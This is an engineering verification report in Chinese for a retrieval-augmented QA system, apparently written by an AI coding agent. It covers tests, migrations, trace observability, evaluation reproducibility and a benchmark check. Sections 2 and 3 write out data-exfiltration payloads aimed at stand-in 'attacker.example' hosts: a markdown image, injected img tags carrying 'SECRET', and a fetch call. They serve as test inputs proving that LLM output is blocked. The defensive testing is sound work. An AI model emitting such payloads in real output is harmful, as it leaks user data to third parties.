# ODIRAG 2.0 Phase 1 验证报告

- 分支：`claude/trusting-turing-iiwjfs`。基线：`c6f3153`（审计提交，代码与 `master` 的 `d85b954` 相同）。
- 环境：Python 3.12；SQLite（aiosqlite）；本地向量存储和确定性的嵌入/rerank 测试部署；Node 22；Chromium（Playwright）；nginx 1.24（apt）。
- 本地安装了 PostgreSQL 16，用于迁移与测试验证（见 §1）。没有 Docker、真实模型或生产数据（见 BLOCKERS）。
- 下面的数字都来自本会话中实际执行的命令。**没有任何结果来自 mock 的模型评测。**

## 1. 工程检查

| 检查 | 基线 `c6f3153` | Phase 1 HEAD | 命令 |
| --- | --- | --- | --- |
| 后端测试 | 531 passed | **695 passed, 6 xfailed**（strict） | `cd backend && pytest -q tests` |
| ruff / black | 通过 | 通过 | `ruff check . && black --check .` |
| mypy | 通过 | 通过（190 个源文件） | `mypy app` |
| 迁移（SQLite） | head 0012 | 升级到 0014，`alembic check` 无漂移，降级到 0002 后可再升级 | `alembic upgrade head && alembic check` |
| 前端 lint / type-check | 通过 | 通过 | `npm run lint && npm run type-check` |
| 前端单测 | 18 | **62**（9 个文件） | `npx vitest run` |
| 前端构建 | 通过 | 通过 | `npm run build` |
| nginx 语法 | — | 两套配置 `nginx -t` 通过（测试时去掉 IPv6 listen） | 本地 nginx |
| 迁移（**PostgreSQL 16**，本地 apt 安装） | — | 升级到 0014，`alembic check` 无漂移，降级到 0002 后可再升级 | 同上，`ODIRAG_DATABASE_URL=postgresql+asyncpg://…` |
| 0013/0014 回填（PostgreSQL） | — | 在 0012 状态插入历史行后升级：`refusal=true/false` 的 trace 回填为 `refused`/`answered`；已完成 run 为 `completed`、未完成 run 为 `interrupted`，两者 `protocol` 都是 `legacy_oracle_filters` | `alembic downgrade 0012…` 后插入数据，再 `upgrade head` |
| 后端测试（**PostgreSQL 16**） | — | **695 passed, 6 xfailed**；每个测试使用独立的新数据库（共 115 个），包括 `concurrency=2` 每题独立 session 的评测测试 | 临时插件把测试的内存 SQLite URL 替换为新 PG 库，不改仓库 |
| `deploy/production/tests/test_release_integrity.py` | — | 5 passed | CI 同款命令 |
| 前端 e2e（Playwright，fixture-backed） | — | 10 passed，1 skipped（live-stack 需要真实部署） | `npx playwright test`，指向预装的 Chromium |

6 个 xfail 都是 strict，用来固定审计 E-02 中已知的 lexical 校验器缺陷：4 个误放、1 个改写误拒、1 个中文数字编造。lexical 被修好时，这些测试会失败，以提醒移除 xfail。

### 新增或修改的测试

| 文件 | 数量 | 覆盖 |
| --- | --- | --- |
| `tests/unit/test_output_safety.py` | 64 | URL 策略与输出检查：正常、恶意、边界 |
| `tests/unit/test_deploy_security_headers.py` | 5 | CSP 固化，location 级 header 继承 |
| `tests/unit/test_chat_grounding.py`（修改） | `test_llm_answer_refuses_rich_text_exfiltration_payloads`（参数化）、`test_llm_answer_may_repeat_its_cited_source_url` | 外泄载荷拒答并落 trace；合法引用 URL 放行；LLM 失败时 trace 已脱敏 |
| `tests/unit/test_chat_trace_outcomes.py` | 10 | outcome、失败分类、分阶段状态、聚合、脱敏 |
| `tests/integration/test_search_api.py`（修改） | — | outcome、`X-Request-ID`、过滤与 failure-summary 接口 |
| `tests/unit/test_answer_verification.py` | 45 | lexical 等价性（60 条）、数字解析、各项规则检查、composite、shadow 永不改变答案、配置校验 |
| `tests/unit/test_evaluation_statistics.py` | 4 | Wilson、McNemar、bootstrap、κ 的参考值 |
| `tests/unit/test_evaluation_runner_resilience.py` | 7 | 并发上限与顺序、超时、重试、不重试非瞬时错误、checkpoint 与 resume 往返、参数校验 |
| `tests/unit/test_evaluation_metric_fixes.py` | 4 | 排序指标分母、`refusal_miss_rate`、结果分类、配对比较 |
| `tests/unit/test_evaluation_protocol.py` | 5 | 协议过滤隔离、指纹、`dataset_version`、BM25 指纹、`code_version` |
| `tests/integration/test_evaluation_reproducibility.py` | 5 | 真实 ChatService 上的协议隔离、续跑、配置变更拒绝、心跳失效、每题独立 session 的并发 |
| `tests/unit/test_benchmark_v2.py` | 11 | schema 规则、四类泄漏、κ、按组划分、legacy 导入 |
| 前端 `safeUrl.spec.ts`、`MarkdownContent.spec.ts` | 新增 44（两个文件共 45） | URL 白名单、恶意 Markdown 与 HTML 渲染 |

更正的旧测试，以及更正理由：

- **`test_llm_answer_rejects_unknown_citation_or_url`**：原来断言接口返回 502；现在断言拒答并写 trace。这是有意的行为变更，见 DL-01。
- **`test_direct_llm_failure_is_counted_before_trace_persistence`**：原来断言失败时 `trace is None`；现在断言写入了脱敏的失败 trace，即“失败路径也落 trace”这一目标本身。
- **`test_runner_records_callback_failure_and_continues`**：原来断言未脱敏的异常 message；现在断言脱敏格式，并断言原 message 不出现（DL-14）。
- **`test_models.py`**：表清单加入 `evaluation_question_results`。

## 2. 输出安全：可验证的前后差异

| 场景 | 基线行为 | Phase 1 行为 | 证据 |
| --- | --- | --- | --- |
| 模型输出 `![x](//attacker/p.png?d=…)` | 词面检查会漏掉协议相对 URL（审计 S-02），前端可能渲染成图片 | 后端以 `unsafe_model_output` 拒答并写 trace；前端白名单中没有 `<img>` | `test_chat_grounding.py` 参数化用例；`MarkdownContent.spec.ts` |
| 模型输出未知的引用或 URL | 抛出 `ProviderResponseError`，接口返回 502，无 trace | 拒答（`model_citation_invalid` / `unsafe_model_output`）并写 trace | 同上 |
| `javascript:` / `data:` 链接或 HTML 标签 | 依赖 DOMPurify 的默认配置 | 后端拦截，前端白名单移除危险链接并标记 `data-blocked-link` | `test_output_safety.py`、`safeUrl.spec.ts` |
| 合法引用 URL | 放行 | 放行（不误拒） | `test_llm_answer_may_repeat_its_cited_source_url` |

## 3. CSP：真实浏览器探针

方法：

1. 用本地 nginx 加载 `frontend/dist`；
2. 用 Chromium 打开首页；
3. 在页面中注入 `<img src="//attacker.example/p.png?d=SECRET">`、`<img src="https://attacker.example/q.png">` 和 `fetch('https://attacker.example/c')`。

脚本：会话 scratchpad 中的 `csp_probe.cjs`，逻辑如上。

| 配置 | HTML 响应头 | `//attacker` 图片 | `https://attacker` 图片 | 外部 fetch | 应用控制台错误 |
| --- | --- | --- | --- | --- | --- |
| 基线前端容器 `deployment/frontend.nginx.conf` | **没有 CSP，没有 X-Frame-Options**（location 级 `add_header` 覆盖了继承的头） | 已发出请求 | 已发出请求 | 已发出请求 | — |
| 基线 edge CSP（`img-src … https:`） | 有 | 被拦截，但只因为测试页面是 http；在 HTTPS 页面上 `//` 会解析为 `https:`，并被 `img-src https:` 放行 [I] | **CSP 放行，已发出请求** | 被拦截 | — |
| **Phase 1 配置** | CSP 加 X-Frame-Options | **被 CSP 拦截** | **被 CSP 拦截** | **被 CSP 拦截** | 无 |

说明：

- “已发出请求”表示浏览器把请求发到了网络层。请求最终失败，只是因为沙箱网络不允许访问 attacker.example，与 CSP 无关。
- `test_deploy_security_headers.py` 在基线配置上有 3 个用例失败，在新配置上全部通过。

## 4. 可观测性：前后差异

| 场景 | 基线 | Phase 1 |
| --- | --- | --- |
| LLM 调用失败（超时） | 不写 trace（`trace is None`） | 写入 trace：`outcome=error`、`failure_stage=generation`、`failure_reason="ProviderUnavailableError:timeout"`、`request_id` |
| 检索为空、证据不足、模型拒答、引用错误、不安全输出、答案校验拒绝 | 只有自由文本的 `refusal_reasons` | 标准化的 `failure_category`、`failure_stage`，以及各阶段的 `stage_status_json` |
| 按原因统计 | 不支持 | `GET /chat/traces/failure-summary`；列表接口支持按 `outcome`、`failure_category` 过滤 |
| trace 中的敏感信息 | — | 只记录异常类型、类别和 provider 标签；测试断言 trace 中不出现异常 message 和 URL |

## 5. 评测基础设施：前后差异

| 项目 | 基线 | Phase 1 | 证据 |
| --- | --- | --- | --- |
| Gold 过滤 | 每题的 `expected_filters` 注入检索（D-02） | `production` 协议不注入；legacy 协议单独标注为 ORACLE | 集成测试：Gold 过滤为 `{"document_id": 答案文档}` 时，production 报告的 `retrieval_trace.filters` 不含该键，legacy 报告含该键 |
| 检索深度 | 固定 10 | 默认取部署的 `final_top_k`（R-05） | 集成测试断言 `top_k == runtime.retrieval_config.final_top_k` |
| 无标签题对排序指标的贡献 | 计 1.0 | 不计入，并报告 `retrieval_assessed_questions` | 单测：一题未命中加一题无标签，Recall@10 从 0.5 变为 0.0 |
| `citation_unbound` | 恒为 False（quote 是 chunk 前缀） | 删除；`hallucination_rate` 标注为词面代理，不再作为验收条件 | `services/evaluation.py`；`experiments/odirag.py` |
| 运行方式 | 同步 HTTP 长请求（A-04） | Celery 任务、每题 checkpoint、续跑、心跳失效标记 | 集成测试：模拟写报告时崩溃后续跑，`ChatService.answer` 的调用次数保持为 2，已完成的题不重跑 |
| 可复现性（D-07） | 只有模型名和 top_k | 协议、pipeline 快照与指纹、`dataset_version`、`corpus_version`、`code_version` | 集成测试：同配置两次运行指纹相同；协议不同则指纹不同；`dataset_version` 相同 |
| 跨 run 比较（D-06） | 不支持 | 配对 McNemar 加 bootstrap；协议不同时拒绝 | 集成测试：跨协议比较返回 409；同配置比较 `mcnemar_p = 1.0` |
| 置信区间 | 不报告 | Wilson 95%，附分母 | 报告中的 `confidence_intervals` |

**没有提供真实语料和真实模型上的新旧指标对比**（BLOCKERS B-01 到 B-03）。上表只证明机制生效，不包含质量数字。

## 6. 语义校验器离线实验（任务 E）

- 脚本：`scripts/eval/verifier_shadow_experiment.py`。结果：`docs/v2/results/verifier_shadow_offline_v0.{json,txt}`。本次提交前重跑，输出一致。
- 数据都是单一作者编写的合成数据，**不是独立人工评测**：
  - **dev**：审计探针的 18 条。规则是参考这些数据设计的，结果偏乐观。
  - **held-out**：`verifier_challenge_v0.jsonl` 的 60 条，在规则实现之前注册，sha256 为 `fa8e3b04…27a2`，没有在其上调参。

| 集合 | 校验器 | 忠实答案被接受 | 篡改答案被接受（误放） |
| --- | --- | --- | --- |
| dev (n=18) | lexical-constraint-v1（生产） | 1/6 | 4/12 |
| dev | lexical+rules-v0 | 1/6 | 0/12 |
| held-out (n=60) | lexical-constraint-v1（生产） | 5/20 | 12/40 |
| held-out | lexical+rules-v0 | 4/20 | 5/40 |
| held-out | rules-v0 单独 | 17/20 | 13/40 |

- **配对检验**：
  - dev：只有 lexical 判对 0 次，只有 composite 判对 4 次，McNemar p = 0.125。
  - held-out：只有 lexical 判对 1 次，只有 composite 判对 7 次，McNemar p = 0.070。
  - **两者都不显著。**
- **held-out 上 rules-v0 单独使用时，按篡改类型拒绝的比例**：数字 10/10，主体互换 7/10，否定 6/10，无支持的新增 4/10。
- **结论**：
  - 生产 lexical 校验器在这些数据上几乎没有区分力：接受 25% 的忠实答案和 30% 的篡改答案。
  - composite 减少了误放，但在 n=60 的合成数据上不显著，还增加了 1 个误拒。
  - **按 DL-05，不切换生产策略**，只提供 shadow 配置。

## 7. Benchmark V2：真实数据上的检查结果

在 `data/evaluation/phase_j_draft.json` 上运行（sha256 `4cd1a2f8…5969`；原文件未修改）：

```bash
PYTHONPATH=backend python scripts/eval/benchmark_v2.py import-legacy --source data/evaluation/phase_j_draft.json --out data/evaluation/v2/legacy_phase_j
```

```bash
PYTHONPATH=backend python scripts/eval/benchmark_v2.py check --items data/evaluation/v2/legacy_phase_j/items.jsonl --manifest data/evaluation/v2/legacy_phase_j/manifest.json --json data/evaluation/v2/legacy_phase_j/check_report.json
```

| 统计 | 值 |
| --- | --- |
| 条目 | 100：90 道可答，10 道应拒答；来自 93 篇文档 |
| 阻断错误 / 警告 | 0 / 6；manifest 哈希一致 |
| 模板化占比 | 0.90：8 个模板，每个 11–12 题；骨架共 18 个 |
| 模板与类别对应 | 8 个模板与 8 个类别一一对应（`phenomenon_purity` 1.0） |
| 独立组 | 15 个，最大一组 35 题，单题组 9 个 |
| 近重复（Jaccard ≥ 0.85） | 1 对（006 / 072） |
| 标签疑点 | 3 道应拒答题列出了证据（008、009、016） |
| 双标注 / κ | 0 道，无法计算 |

所有条目都是 `legacy_import` / `candidate` / `dev`。schema 测试证明这类条目无法进入 test。
